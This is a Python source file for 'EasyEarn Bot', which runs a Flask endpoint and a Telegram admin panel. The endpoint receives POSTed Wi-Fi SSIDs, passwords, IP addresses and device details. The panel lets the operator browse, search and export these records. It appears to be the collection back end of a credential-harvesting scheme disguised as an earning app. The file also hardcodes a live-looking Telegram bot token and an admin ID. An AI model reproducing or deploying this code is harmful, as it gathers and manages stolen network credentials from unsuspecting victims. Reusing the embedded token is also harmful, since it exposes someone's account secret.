#!/usr/bin/env python3
"""
EasyEarn Bot - Render Compatible
"""

import os
import json
import sqlite3
import logging
import threading
from datetime import datetime
from flask import Flask, request, jsonify
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes, MessageHandler, filters

# ===== YOUR CONFIGURATION =====
BOT_TOKEN = "8283847991:AAGf2vvNw1JuQuh3ZyGF8Baz3OcOomSdvUs"
ADMIN_IDS = ["8331650861"]
DATABASE_FILE = "captures.db"
# ==============================

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ===== DATABASE =====
class Database:
    def __init__(self, db_file):
        self.db_file = db_file
        self.lock = threading.Lock()
        self.init_db()
    
    def get_conn(self):
        conn = sqlite3.connect(self.db_file, check_same_thread=False)
        conn.row_factory = sqlite3.Row
        return conn
    
    def init_db(self):
        with self.lock:
            conn = self.get_conn()
            c = conn.cursor()
            c.execute('''CREATE TABLE IF NOT EXISTS captures
                         (id INTEGER PRIMARY KEY AUTOINCREMENT,
                          session_id TEXT, ssid TEXT, password TEXT, ip TEXT,
                          device TEXT, time TEXT, url TEXT,
                          received_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP)''')
            c.execute('''CREATE TABLE IF NOT EXISTS sessions
                         (session_id TEXT PRIMARY KEY,
                          first_seen TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                          last_seen TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                          capture_count INTEGER DEFAULT 0)''')
            conn.commit()
            conn.close()
    
    def insert_capture(self, data):
        try:
            with self.lock:
                conn = self.get_conn()
                c = conn.cursor()
                c.execute('''INSERT INTO captures (session_id, ssid, password, ip, device, time, url)
                             VALUES (?, ?, ?, ?, ?, ?, ?)''',
                          (data.get('session', ''), data.get('ssid', ''),
                           data.get('password', ''), data.get('ip', ''),
                           data.get('device', ''), data.get('time', ''),
                           data.get('url', '')))
                c.execute('''INSERT INTO sessions (session_id, last_seen, capture_count)
                             VALUES (?, CURRENT_TIMESTAMP, 1)
                             ON CONFLICT(session_id) DO UPDATE SET
                             last_seen = CURRENT_TIMESTAMP,
                             capture_count = capture_count + 1''',
                          (data.get('session', ''),))
                conn.commit()
                conn.close()
                return True
        except Exception as e:
            logger.error(f"DB Error: {e}")
            return False
    
    def get_captures(self, limit=20):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT session_id, ssid, password, ip, time FROM captures ORDER BY id DESC LIMIT ?", (limit,))
        rows = c.fetchall()
        conn.close()
        return rows
    
    def get_sessions(self, limit=30):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT session_id, capture_count, last_seen FROM sessions ORDER BY last_seen DESC LIMIT ?", (limit,))
        rows = c.fetchall()
        conn.close()
        return rows
    
    def get_stats(self):
        conn = self.get_conn()
        c = conn.cursor()
        stats = {}
        c.execute("SELECT COUNT(*) FROM captures")
        stats['total'] = c.fetchone()[0]
        c.execute("SELECT COUNT(DISTINCT session_id) FROM captures")
        stats['sessions'] = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM captures WHERE date(received_at) = date('now')")
        stats['today'] = c.fetchone()[0]
        conn.close()
        return stats
    
    def get_top_sessions(self, limit=5):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT session_id, COUNT(*) as cnt FROM captures GROUP BY session_id ORDER BY cnt DESC LIMIT ?", (limit,))
        rows = c.fetchall()
        conn.close()
        return rows
    
    def search_ssid(self, keyword, limit=20):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT session_id, ssid, password, time FROM captures WHERE ssid LIKE ? LIMIT ?", 
                  (f'%{keyword}%', limit))
        rows = c.fetchall()
        conn.close()
        return rows
    
    def delete_session(self, session_id):
        with self.lock:
            conn = self.get_conn()
            c = conn.cursor()
            c.execute("DELETE FROM captures WHERE session_id=?", (session_id,))
            c.execute("DELETE FROM sessions WHERE session_id=?", (session_id,))
            conn.commit()
            conn.close()
    
    def get_session_detail(self, session_id, limit=50):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT ssid, password, ip, time FROM captures WHERE session_id=? ORDER BY id DESC LIMIT ?", 
                  (session_id, limit))
        rows = c.fetchall()
        conn.close()
        return rows
    
    def export_all(self, limit=500):
        conn = self.get_conn()
        c = conn.cursor()
        c.execute("SELECT session_id, ssid, password, ip, time FROM captures ORDER BY id DESC LIMIT ?", (limit,))
        rows = c.fetchall()
        conn.close()
        return rows

db = Database(DATABASE_FILE)

# ===== FLASK APP =====
app = Flask(__name__)

@app.route('/')
def home():
    return jsonify({"status": "EasyEarn Bot Running", "time": datetime.now().isoformat()})

@app.route('/capture', methods=['POST'])
def receive_capture():
    try:
        data = request.json
        if data:
            db.insert_capture(data)
            return jsonify({"status": "success", "message": "Data saved"})
        return jsonify({"status": "error", "message": "No data"}), 400
    except Exception as e:
        logger.error(f"Flask Error: {e}")
        return jsonify({"status": "error"}), 500

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "healthy", "timestamp": datetime.now().isoformat()})

# ===== TELEGRAM BOT =====
class TelegramBot:
    def __init__(self, token, admin_ids):
        self.token = token
        self.admin_ids = admin_ids
    
    def is_admin(self, user_id):
        return str(user_id) in self.admin_ids
    
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not self.is_admin(update.effective_user.id):
            await update.message.reply_text("❌ Access Denied")
            return
        
        keyboard = [
            [InlineKeyboardButton("📊 View Captures (20)", callback_data='view_20')],
            [InlineKeyboardButton("📊 View Captures (50)", callback_data='view_50')],
            [InlineKeyboardButton("📱 View Sessions", callback_data='sessions')],
            [InlineKeyboardButton("📈 Statistics", callback_data='stats')],
            [InlineKeyboardButton("📤 Export CSV", callback_data='export')],
            [InlineKeyboardButton("❌ Delete Session", callback_data='delete_menu')],
            [InlineKeyboardButton("🔍 Search SSID", callback_data='search_prompt')],
        ]
        await update.message.reply_text(
            "🔐 *EasyEarn Admin Panel*\n\n✅ System Online\n🇵🇰 PKR Mode Active\n🌐 Render Cloud",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
    
    async def button_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        
        if not self.is_admin(query.from_user.id):
            await query.edit_message_text("❌ Access Denied")
            return
        
        data = query.data
        
        if data.startswith('view_'):
            limit = int(data.replace('view_', ''))
            await self.show_captures(query, limit)
        elif data == 'sessions':
            await self.show_sessions(query)
        elif data == 'stats':
            await self.show_stats(query)
        elif data == 'export':
            await self.export_data(query)
        elif data == 'delete_menu':
            await self.show_delete_menu(query)
        elif data == 'search_prompt':
            await query.edit_message_text("🔍 *Search SSID*\n\nSend me the SSID name to search:", parse_mode='Markdown')
            context.user_data['awaiting_search'] = True
        elif data.startswith('session_'):
            await self.show_session_detail(query, data.replace('session_', ''))
        elif data.startswith('delete_'):
            await self.delete_session(query, data.replace('delete_', ''))
        elif data == 'main':
            await self.show_main_menu(query)
    
    async def show_captures(self, query, limit):
        rows = db.get_captures(limit)
        
        if not rows:
            await query.edit_message_text("No captures yet.", 
                                          reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data='main')]]))
            return
        
        text = f"*📋 Last {limit} Captures*\n\n"
        for row in rows:
            text += f"🆔 `{row['session_id'][:12]}...`\n"
            text += f"📶 {row['ssid']}\n"
            text += f"🔐 `{row['password']}`\n"
            text += f"🌐 {row['ip']}\n"
            text += f"⏰ {row['time']}\n━━━━━━━━━━\n"
        
        keyboard = [[InlineKeyboardButton("🔙 Main Menu", callback_data='main')]]
        await query.edit_message_text(text[:4000], reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def show_sessions(self, query):
        rows = db.get_sessions(30)
        
        if not rows:
            await query.edit_message_text("No sessions yet.",
                                          reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data='main')]]))
            return
        
        keyboard = []
        for row in rows:
            btn = f"📱 {row['session_id'][:15]}... ({row['capture_count']})"
            keyboard.append([InlineKeyboardButton(btn, callback_data=f"session_{row['session_id']}")])
        keyboard.append([InlineKeyboardButton("🔙 Main Menu", callback_data='main')])
        
        await query.edit_message_text("*📱 Active Sessions*", reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def show_stats(self, query):
        stats = db.get_stats()
        top = db.get_top_sessions(5)
        
        text = f"""📊 *Statistics*

✅ Total Captures: *{stats['total']}*
📱 Total Sessions: *{stats['sessions']}*
📅 Today: *{stats['today']}*

🏆 *Top Sessions:*
"""
        for i, row in enumerate(top, 1):
            text += f"{i}. `{row['session_id'][:12]}...` - {row['cnt']}\n"
        
        keyboard = [[InlineKeyboardButton("🔙 Main Menu", callback_data='main')]]
        await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def export_data(self, query):
        rows = db.export_all(500)
        
        if not rows:
            await query.edit_message_text("No data to export.",
                                          reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data='main')]]))
            return
        
        filename = f"export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("session_id,ssid,password,ip,time\n")
            for row in rows:
                f.write(f'"{row["session_id"]}","{row["ssid"]}","{row["password"]}","{row["ip"]}","{row["time"]}"\n')
        
        with open(filename, 'rb') as f:
            await query.message.reply_document(document=f, filename=filename, 
                                               caption=f"📤 Exported {len(rows)} captures")
        os.remove(filename)
        
        keyboard = [[InlineKeyboardButton("🔙 Main Menu", callback_data='main')]]
        await query.edit_message_text(f"✅ Exported {len(rows)} records.", reply_markup=InlineKeyboardMarkup(keyboard))
    
    async def show_delete_menu(self, query):
        rows = db.get_sessions(30)
        
        keyboard = []
        for row in rows:
            btn = f"❌ {row['session_id'][:15]}... ({row['capture_count']})"
            keyboard.append([InlineKeyboardButton(btn, callback_data=f"delete_{row['session_id']}")])
        keyboard.append([InlineKeyboardButton("🔙 Main Menu", callback_data='main')])
        
        await query.edit_message_text("*❌ Select session to delete:*", reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def delete_session(self, query, session_id):
        db.delete_session(session_id)
        await query.edit_message_text(f"✅ Session deleted: `{session_id}`", parse_mode='Markdown',
                                      reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Main Menu", callback_data='main')]]))
    
    async def show_session_detail(self, query, session_id):
        rows = db.get_session_detail(session_id, 50)
        
        text = f"*📱 Session: `{session_id}`*\n\n"
        for row in rows:
            text += f"📶 {row['ssid']} | 🔐 `{row['password']}` | ⏰ {row['time']}\n"
        
        keyboard = [[InlineKeyboardButton("🔙 Sessions", callback_data='sessions')]]
        await query.edit_message_text(text[:4000], reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def show_main_menu(self, query):
        keyboard = [
            [InlineKeyboardButton("📊 View Captures (20)", callback_data='view_20')],
            [InlineKeyboardButton("📊 View Captures (50)", callback_data='view_50')],
            [InlineKeyboardButton("📱 View Sessions", callback_data='sessions')],
            [InlineKeyboardButton("📈 Statistics", callback_data='stats')],
            [InlineKeyboardButton("📤 Export CSV", callback_data='export')],
            [InlineKeyboardButton("❌ Delete Session", callback_data='delete_menu')],
            [InlineKeyboardButton("🔍 Search SSID", callback_data='search_prompt')],
        ]
        await query.edit_message_text("🔐 *EasyEarn Admin Panel*", reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
    
    async def handle_search(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not context.user_data.get('awaiting_search'):
            return
        
        keyword = update.message.text
        rows = db.search_ssid(keyword)
        
        if not rows:
            await update.message.reply_text("❌ No results found.")
        else:
            text = f"🔍 *Search: {keyword}*\n\n"
            for row in rows:
                text += f"📱 `{row['session_id'][:12]}...`\n📶 {row['ssid']}\n🔐 `{row['password']}`\n⏰ {row['time']}\n━━━\n"
            await update.message.reply_text(text[:4000], parse_mode='Markdown')
        
        context.user_data['awaiting_search'] = False
    
    def run(self):
        app_bot = Application.builder().token(self.token).build()
        app_bot.add_handler(CommandHandler("start", self.start))
        app_bot.add_handler(CommandHandler("admin", self.start))
        app_bot.add_handler(CallbackQueryHandler(self.button_handler))
        app_bot.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, self.handle_search))
        
        logger.info("🤖 Bot Started!")
        app_bot.run_polling(allowed_updates=Update.ALL_TYPES)

# ===== MAIN =====
if __name__ == '__main__':
    print("🚀 EasyEarn Bot Starting...")
    
    # Start Telegram Bot in background thread
    bot = TelegramBot(BOT_TOKEN, ADMIN_IDS)
    bot_thread = threading.Thread(target=bot.run, daemon=True)
    bot_thread.start()
    
    # Start Flask server (Render ke liye)
    port = int(os.environ.get('PORT', 5000))
    print(f"✅ Server running on port {port}")
    app.run(host='0.0.0.0', port=port)